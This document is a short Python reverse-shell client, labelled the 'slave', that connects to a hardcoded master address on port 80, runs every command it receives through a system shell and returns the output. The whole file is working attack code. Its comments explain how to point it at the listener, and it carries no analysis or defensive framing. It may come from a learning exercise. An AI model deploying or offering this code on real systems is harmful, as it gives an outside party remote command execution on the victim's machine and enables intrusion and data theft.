import socket
import subprocess

slave = socket.socket()
host = "172.24.41.46" # This should be the master's IP
port = 80 # This should match the master's listening port
slave.connect((host, port))

while True:
    command = slave.recv(1024).decode()

    # This 'if' block is specifically for handling the 'exit' command
    if command == "exit":
        slave.send("Exiting shell.".encode()) # Send confirmation
        break # This breaks out of the while loop, ending the slave's execution

    # For any command *other* than "exit", the code below executes
    output = "output:\n"
    try:
        output += subprocess.getoutput(command)
    except Exception as e:
        output += f"Error executing command: {e}"

    slave.send(output.encode())

slave.close()